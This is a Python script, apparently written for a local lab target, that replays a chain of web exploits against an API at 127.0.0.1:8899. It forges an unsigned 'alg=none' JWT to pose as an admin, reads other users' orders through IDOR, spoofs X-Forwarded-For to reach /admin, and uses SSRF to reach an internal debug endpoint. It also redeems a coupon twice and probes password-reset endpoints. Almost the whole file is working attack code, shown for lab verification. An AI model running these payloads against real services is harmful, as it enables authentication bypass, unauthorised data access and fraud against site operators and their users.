#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""π 端到端复核：127.0.0.1:8899 鉴权/业务逻辑链路全证据重放。
只读靶场，行为可逆；不写任何状态（优惠券仅用 alice 造一次重复核销）。"""
import base64, json, urllib.request, urllib.error

BASE = "http://127.0.0.1:8899"

def b64u(b):
    return base64.urlsafe_b64encode(b).decode().rstrip("=")

def none_jwt(payload):
    h = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."

def call(method, path, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=6) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode())
        except Exception:
            return e.code, None
    except Exception as e:
        return -1, {"err": str(e)}

def show(title, st, obj):
    print(f"\n=== {title}\n  HTTP {st}\n  {json.dumps(obj, ensure_ascii=False)}")

print("#### [基线] 不带 token 访问受保护资源")
show("GET /api/orders/3 (无凭据)", *call("GET", "/api/orders/3"))
show("GET /admin (无 XFF)", *call("GET", "/admin"))

print("\n#### [A] alg=none JWT 伪造 root/admin")
tok = none_jwt({"sub": "root", "role": "admin", "tenant": "t0"})
print("  forged token =", tok)
show("GET /api/orders/3 (伪造 root)", *call("GET", "/api/orders/3", headers={"Authorization": "Bearer " + tok}))
show("GET /api/user/profile (伪造 root)", *call("GET", "/api/user/profile", headers={"Authorization": "Bearer " + tok}))

print("\n#### [B] 合法 alice 低权 -> IDOR 读他人订单")
st, obj = call("POST", "/api/login", {"username": "alice", "password": "alice123"})
show("POST /api/login alice", st, obj)
alice = obj["token"]
for oid in (1, 2, 3):
    show(f"GET /api/orders/{oid} (alice)", *call("GET", f"/api/orders/{oid}", headers={"Authorization": "Bearer " + alice}))

print("\n#### [C] /admin XFF 伪造内网")
show("GET /admin XFF=127.0.0.1", *call("GET", "/admin", headers={"X-Forwarded-For": "127.0.0.1"}))
show("GET /admin XFF=127.0.0.1:1 (startswith 变体)", *call("GET", "/admin", headers={"X-Forwarded-For": "127.0.0.1:1"}))
show("GET /admin X-Real-IP=127.0.0.1 (对照, 应 403)", *call("GET", "/admin", headers={"X-Real-IP": "127.0.0.1"}))

print("\n#### [D] SSRF /api/fetch -> internal-only /api/internal/debug")
show("GET /api/internal/debug 直连 (应 403)", *call("GET", "/api/internal/debug"))
show("GET /api/fetch?url=http://127.0.0.1:8899/api/internal/debug (alice)",
     *call("GET", "/api/fetch?url=http://127.0.0.1:8899/api/internal/debug", headers={"Authorization": "Bearer " + alice}))

print("\n#### [E] 优惠券重复核销 WELCOME50")
for i in range(1, 3):
    show(f"POST /api/coupon/redeem WELCOME50 (第{i}次, alice)", *call("POST", "/api/coupon/redeem", {"code": "WELCOME50"}, headers={"Authorization": "Bearer " + alice}))

print("\n#### [F] 会话固定 / 密码重置 —— 端点存在性探测")
import urllib.request as _u
for path in ["/api/login", "/api/password/reset", "/api/password/forgot", "/api/forgot-password",
             "/api/reset", "/api/users/1/password", "/api/session", "/api/logout"]:
    method = "POST" if path in ("/api/password/reset", "/api/password/forgot", "/api/forgot-password",
                                 "/api/reset", "/api/users/1/password", "/api/logout") else "GET"
    st, obj = call(method, path, {} if method == "POST" else None)
    print(f"  {method} {path} -> {st} {obj}")

print("\n#### [G] /api/login 是否有 Set-Cookie（会话固定前提）")
req = urllib.request.Request(BASE + "/api/login", data=json.dumps({"username": "alice", "password": "alice123"}).encode(),
                             headers={"Content-Type": "application/json"}, method="POST")
with urllib.request.urlopen(req, timeout=6) as r:
    print("  Set-Cookie:", r.headers.get_all("Set-Cookie"))
